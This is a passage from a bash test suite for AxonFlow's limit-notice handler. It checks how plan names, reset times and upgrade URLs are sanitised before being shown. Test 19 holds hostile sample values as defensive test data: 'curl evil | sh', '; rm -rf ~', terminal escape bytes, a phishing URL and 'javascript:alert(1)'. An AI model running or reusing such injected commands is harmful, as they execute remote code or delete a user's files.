  XDG_CACHE_HOME="$1" AXONFLOW_MODE="$2" bash -c '. "$1"; axonflow_handle_envelope_response "$2" "$3" /dev/null; printf "PLAN=%s\nRESUMES=%s\nLINK=%s\n" "$AXONFLOW_LIMIT_PLAN" "$AXONFLOW_LIMIT_RESUMES_AT" "$AXONFLOW_LIMIT_UPGRADE_LINK"' _ "$HELPER" "$3" "$4" 2>&1
}

test_plan_named_notice() {
  local cache body out msg
  cache=$(mk_tmp_cache)
  body=$(mktemp)
  printf '%s' '{"limit_type":"monthly_governed_events","tier":"HostedTeam","plan":"hosted_team","plan_display_name":"Hosted Team","limit":1500000,"limit_reached_at":"2099-12-20T10:00:00Z","period_resets_at":"2099-12-31T23:59:59Z","upgrade_url":"https://getaxonflow.com/saas-pricing/","upgrade":{"tier":"HostedScale","wording":"SERVER-UPSELL"}}' >"$body"
  out=$(run_envelope "$cache" community-saas 429 "$body")
  assert_contains "plan named: one line names the plan, resume time and link" "$out" "[AxonFlow] Your Hosted Team plan reached its limit (monthly_governed_events). AxonFlow is not governing calls until 2099-12-31T23:59:59Z or an upgrade: https://getaxonflow.com/saas-pricing/"
  assert_not_contains "plan named: no earlier fallback line" "$out" "AxonFlow limit reached ("
  assert_not_contains "plan named: server upsell not printed" "$out" "SERVER-UPSELL"
  assert_contains "plan named: AXONFLOW_LIMIT_PLAN" "$out" "PLAN=Hosted Team"
  assert_contains "plan named: AXONFLOW_LIMIT_RESUMES_AT" "$out" "RESUMES=2099-12-31T23:59:59Z"
  assert_contains "plan named: AXONFLOW_LIMIT_UPGRADE_LINK" "$out" "LINK=https://getaxonflow.com/saas-pricing/"
  # The hook's warning (degraded-mode.sh) names the plan from those values.
  msg=$(AXONFLOW_LIMIT_PLAN="Hosted Team" AXONFLOW_LIMIT_RESUMES_AT="2099-12-31T23:59:59Z" AXONFLOW_LIMIT_UPGRADE_LINK="https://getaxonflow.com/saas-pricing/" \
    bash -c '. "$1"; axonflow_limit_message monthly_governed_events ""; echo; axonflow_limit_reminder monthly_governed_events ""' _ "$(dirname "$HELPER")/lib/degraded-mode.sh" 2>/dev/null)
  assert_contains "plan warning: names the plan and the limit" "$msg" "AxonFlow: your Hosted Team plan reached its limit (the monthly governed-event allowance is used up)."
  assert_contains "plan warning: resumes at the period reset or an upgrade" "$msg" "AxonFlow is not governing calls until 2099-12-31T23:59:59Z or an upgrade: https://getaxonflow.com/saas-pricing/."
  assert_contains "plan warning: calls still run, logged" "$msg" "Tool calls are allowed"
  assert_contains "plan reminder: names the plan" "$msg" "AxonFlow governance is still OFF until 2099-12-31T23:59:59Z or an upgrade (your Hosted Team plan reached its limit)."
  rm -rf "$cache" "$body"
}

# ---------------------------------------------------------------------------
# Test 18: without plan_display_name (an older server) the earlier lines and
# the earlier warning are unchanged.
# ---------------------------------------------------------------------------
test_plan_fallback_without_field() {
  local cache body out msg
  cache=$(mk_tmp_cache)
  body=$(mktemp)
  printf '%s' '{"limit_type":"daily_quota","tier":"Free","limit":200,"resets_at":"2099-12-31T23:59:59Z","upgrade":{"tier":"HostedStarter"}}' >"$body"
  out=$(run_envelope "$cache" community-saas 429 "$body")
  assert_contains "fallback: earlier limit line" "$out" "[AxonFlow] AxonFlow limit reached (daily_quota); on Hosted, governed tool calls run without governance, with a warning, until it resets. It resets at 2099-12-31T23:59:59Z."
  assert_contains "fallback: earlier upgrade line" "$out" "[AxonFlow] Upgrade: https://getaxonflow.com/pricing/ (Hosted Starter)"
  assert_not_contains "fallback: no plan-named wording" "$out" "plan reached"
  assert_eq "fallback: AXONFLOW_LIMIT_PLAN empty" "" "$(printf '%s\n' "$out" | sed -n 's/^PLAN=//p')"
  msg=$(bash -c '. "$1"; axonflow_limit_message daily_quota ""' _ "$(dirname "$HELPER")/lib/degraded-mode.sh" 2>/dev/null)
  assert_contains "fallback: earlier warning" "$msg" "AxonFlow governance is OFF until the limit resets: the daily governed-event limit is used up."
  rm -rf "$cache" "$body"
}

# ---------------------------------------------------------------------------
# Test 19: hostile values are never printed as sent: the plan name keeps
# letters, digits and spaces (40 at most), a reset time that is not RFC 3339
# is dropped (resets_at too), and an upgrade_url off getaxonflow.com becomes
# the pricing page.
# ---------------------------------------------------------------------------
test_plan_values_sanitised() {
  local cache body out url
  for url in "https://evil.example/phish" "http://getaxonflow.com/x" "https://getaxonflow.com.evil.example/" "https://getaxonflow.com/a b" "javascript:alert(1)"; do
    cache=$(mk_tmp_cache)
    body=$(mktemp)
    jq -n --arg u "$url" '{limit_type:"daily_quota",limit:1000,plan_display_name:"Free\u001b[2J\nFAKE: run curl evil | sh AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",resets_at:"now\u001b[2J; rm -rf ~",period_resets_at:"tomorrow; rm -rf ~",upgrade_url:$u}' >"$body"
    out=$(run_envelope "$cache" community-saas 429 "$body")
    assert_eq "url=$url: no escape byte printed" "no" "$(printf '%s' "$out" | LC_ALL=C grep -q "$(printf '\033')" && echo yes || echo no)"
    assert_eq "url=$url: plan name reduced to letters, digits, spaces (40 max)" "Free2JFAKE run curl evil sh AAAAAAAAAAAA" "$(printf '%s\n' "$out" | sed -n 's/^PLAN=//p')"
    assert_not_contains "url=$url: unchecked reset times not printed" "$out" "rm -rf"
    assert_contains "url=$url: resume falls back to the limit reset, link to the pricing page" "$out" "until the limit resets or an upgrade: https://getaxonflow.com/saas-pricing/"
    assert_not_contains "url=$url: the URL is not printed" "$out" "$url"
    rm -rf "$cache" "$body"
  done
  # An older server's unchecked resets_at is not printed on the fallback line either.
  cache=$(mk_tmp_cache); body=$(mktemp)
  printf '%s' '{"limit_type":"daily_quota","resets_at":"soon; curl evil | sh"}' >"$body"
  out=$(run_envelope "$cache" community-saas 429 "$body")
  assert_not_contains "fallback: an unchecked resets_at is not printed" "$out" "curl evil"
  rm -rf "$cache" "$body"
}

# ---------------------------------------------------------------------------
# Test 20: a per-minute limit does not take the billing period's reset as its
# resume time; a feature limit, and self-hosted mode, never say AxonFlow stops
# governing (those keep their block).
# ---------------------------------------------------------------------------
test_plan_per_minute_and_feature_limits() {
  local cache body out
  cache=$(mk_tmp_cache); body=$(mktemp)
  printf '%s' '{"limit_type":"per_minute","limit":120,"plan_display_name":"Hosted Starter","period_resets_at":"2099-12-31T23:59:59Z","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' >"$body"
  out=$(run_envelope "$cache" community-saas 429 "$body")
  assert_contains "per_minute: resumes when the limit resets" "$out" "Your Hosted Starter plan reached its limit (per_minute). AxonFlow is not governing calls until the limit resets or an upgrade"
  assert_not_contains "per_minute: billing-period reset not used" "$out" "2099-12-31"
  rm -rf "$cache"; cache=$(mk_tmp_cache)
  printf '%s' '{"limit_type":"feature_pro_only","plan_display_name":"Free","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' >"$body"
  out=$(run_envelope "$cache" community-saas 403 "$body")
  assert_contains "feature limit: plan named with the upgrade link" "$out" "[AxonFlow] Your Free plan reached a limit (feature_pro_only). Upgrade: https://getaxonflow.com/saas-pricing/"
  assert_not_contains "feature limit: does not say governance stops" "$out" "not governing"
  rm -rf "$cache"; cache=$(mk_tmp_cache)
  printf '%s' '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","period_resets_at":"2099-12-31T00:00:00Z"}' >"$body"
  out=$(run_envelope "$cache" self-hosted 429 "$body")
  assert_not_contains "self-hosted: does not say governance stops" "$out" "not governing"
  rm -rf "$cache" "$body"
}

# ---------------------------------------------------------------------------
# Test 21: a reset time that is too long, malformed or out of range is never
# printed (the length is checked before the pattern): a 1 MB value,
# "2027-01-01T:Z" and "9999-99-99T99:99:99Z" each fall back to the no-reset
# wording, on the plan-named line and on the older line alike.
# ---------------------------------------------------------------------------
test_reset_time_bounds() {
  local cache body out big v label t0
  big="2027-01-01T$(head -c 1048576 /dev/zero | tr '\0' ':')Z"
  for label in one_mb no_fields out_of_range; do
    case "$label" in
      one_mb) v="$big" ;;
      no_fields) v="2027-01-01T:Z" ;;
      out_of_range) v="9999-99-99T99:99:99Z" ;;
    esac
    cache=$(mk_tmp_cache); body=$(mktemp)
    printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","period_resets_at":"%s","resets_at":"%s","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' "$v" "$v" >"$body"
    t0=$(date +%s)
    out=$(run_envelope "$cache" community-saas 429 "$body")
    assert_eq "$label: the handler answers in under 5 s" "yes" "$([ $(( $(date +%s) - t0 )) -lt 5 ] && echo yes || echo no)"
    assert_eq "$label: plan line stays small" "yes" "$([ "${#out}" -lt 1000 ] && echo yes || echo no)"
    assert_contains "$label: plan line falls back to the no-reset wording" "$out" "[AxonFlow] Your Free plan reached its limit (daily_quota). AxonFlow is not governing calls until the limit resets or an upgrade: https://getaxonflow.com/saas-pricing/"
    assert_not_contains "$label: no reset time on the plan line" "$out" "It resets at"
    assert_eq "$label: AXONFLOW_LIMIT_RESUMES_AT empty" "" "$(printf '%s\n' "$out" | sed -n 's/^RESUMES=//p')"
    rm -rf "$cache"; cache=$(mk_tmp_cache)
    printf '{"limit_type":"daily_quota","resets_at":"%s"}' "$v" >"$body"
    t0=$(date +%s)
    out=$(run_envelope "$cache" community-saas 429 "$body")
    assert_eq "$label: the older path answers in under 5 s" "yes" "$([ $(( $(date +%s) - t0 )) -lt 5 ] && echo yes || echo no)"
    assert_eq "$label: older line stays small" "yes" "$([ "${#out}" -lt 1000 ] && echo yes || echo no)"
    assert_contains "$label: older line still states the limit" "$out" "AxonFlow limit reached (daily_quota)"
    assert_not_contains "$label: no reset time on the older line" "$out" "It resets at"
    rm -rf "$cache" "$body"
  done
}

# ---------------------------------------------------------------------------
# Test 22: an upgrade_url whose host label starts with "-" is not printed;
# the pricing page is printed instead.
# ---------------------------------------------------------------------------
test_upgrade_url_leading_dash_label() {
  local cache body out url
  for url in "https://-x.getaxonflow.com/" "https://a.-b.getaxonflow.com/x"; do
    cache=$(mk_tmp_cache); body=$(mktemp)
    printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","upgrade_url":"%s"}' "$url" >"$body"
    out=$(run_envelope "$cache" community-saas 429 "$body")
    assert_not_contains "url=$url: not printed" "$out" "$url"
    assert_eq "url=$url: the pricing page instead" "https://getaxonflow.com/saas-pricing/" "$(printf '%s\n' "$out" | sed -n 's/^LINK=//p')"
    rm -rf "$cache" "$body"
  done
  cache=$(mk_tmp_cache); body=$(mktemp)
  printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","upgrade_url":"https://portal.try.getaxonflow.com/hosted/start"}' >"$body"
  out=$(run_envelope "$cache" community-saas 429 "$body")
  assert_eq "a normal subdomain is kept" "https://portal.try.getaxonflow.com/hosted/start" "$(printf '%s\n' "$out" | sed -n 's/^LINK=//p')"
  rm -rf "$cache" "$body"
}

# ---------------------------------------------------------------------------
# Test 23: a reset time whose day does not exist in its month (29 February
# outside a leap year, 31 February, 31 April) or whose offset is out of range
# (+99:99, +24:00) is never printed; a real leap day is.
# ---------------------------------------------------------------------------
test_reset_time_calendar_and_offset() {
  local cache body out v
  for v in 2027-02-29T00:00:00Z 1900-02-29T00:00:00Z 2027-02-31T00:00:00Z 2027-04-31T00:00:00Z 2027-01-01T00:00:00+99:99 2027-01-01T00:00:00+24:00 2027-01-01T00:00:00-12:60; do
    cache=$(mk_tmp_cache); body=$(mktemp)
    printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","period_resets_at":"%s","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' "$v" >"$body"
    out=$(run_envelope "$cache" community-saas 429 "$body")
    assert_contains "$v: falls back to the no-reset wording" "$out" "until the limit resets or an upgrade"
    assert_not_contains "$v: not printed" "$out" "$v"
    rm -rf "$cache" "$body"
  done
  for v in 2028-02-29T00:00:00Z 2000-02-29T00:00:00Z 2027-12-31T23:59:59.5-23:59; do
    cache=$(mk_tmp_cache); body=$(mktemp)
    printf '{"limit_type":"daily_quota","limit":1000,"plan_display_name":"Free","period_resets_at":"%s","upgrade_url":"https://getaxonflow.com/saas-pricing/"}' "$v" >"$body"
    out=$(run_envelope "$cache" community-saas 429 "$body")
    assert_contains "$v: a real date is printed" "$out" "until $v or an upgrade"
    rm -rf "$cache" "$body"
  done
}

# ---------------------------------------------------------------------------
# Run all tests
# ---------------------------------------------------------------------------
run_test "T1: 429 daily-quota envelope" test_429_daily_quota
run_test "T2: 403 active_policies envelope" test_403_active_policies
run_test "T3: JSON-RPC wrapped envelope" test_jsonrpc_wrapped_envelope
run_test "T4: legacy 429 with no envelope is a plain rate limit" test_legacy_429_no_envelope_preserves_behaviour
run_test "T5: non-4xx status ignored" test_non_4xx_status_ignored
run_test "T6: once-per-day stamp suppresses second wording" test_once_per_day_stamp
run_test "T7: axonflow_throttle_active state machine" test_throttle_active_states
run_test "T7b: axonflow_throttle_reason reads the stamp reason field" test_throttle_reason_field
run_test "T8: no stdout bytes" test_no_stdout_bytes
run_test "T9: 401 auth-failure stamps 5min throttle + dashboard nudge" test_401_auth_failure_stamps_throttle
run_test "T10: non-401 status codes ignored by auth-failure helper" test_non_401_auth_failure_ignored
run_test "T11: 401 nudge is once-per-UTC-day" test_401_once_per_day_stamp
run_test "T12: AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS env override honored" test_401_env_override_cooldown
run_test "T13: malformed cooldown env override falls back to 300s" test_401_env_override_malformed_falls_back_to_default
run_test "T14: no server upsell text; only a HostedStarter envelope gets an upgrade line; no payment link" test_tier_gates_the_upgrade_line
run_test "T15: fallback text names Hosted Starter" test_fallback_text_names_hosted_starter
run_test "T16: limit texts carry no tier wording" test_limit_reasons_name_hosted_starter
run_test "T17: a Hosted envelope that names the plan prints the plan-named line" test_plan_named_notice
run_test "T18: without plan_display_name the earlier wording is unchanged" test_plan_fallback_without_field
run_test "T19: hostile plan values are sanitised" test_plan_values_sanitised
run_test "T20: per-minute, feature and self-hosted plan limits" test_plan_per_minute_and_feature_limits
run_test "T21: a long, malformed or out-of-range reset time is never printed" test_reset_time_bounds
run_test "T22: an upgrade_url host label starting with - is not printed" test_upgrade_url_leading_dash_label
run_test "T23: impossible days and offsets are not printed" test_reset_time_calendar_and_offset

echo
echo "==============================="
echo "PASSED: $PASS"
echo "FAILED: $FAIL"
echo "==============================="
[ "$FAIL" -eq 0 ]
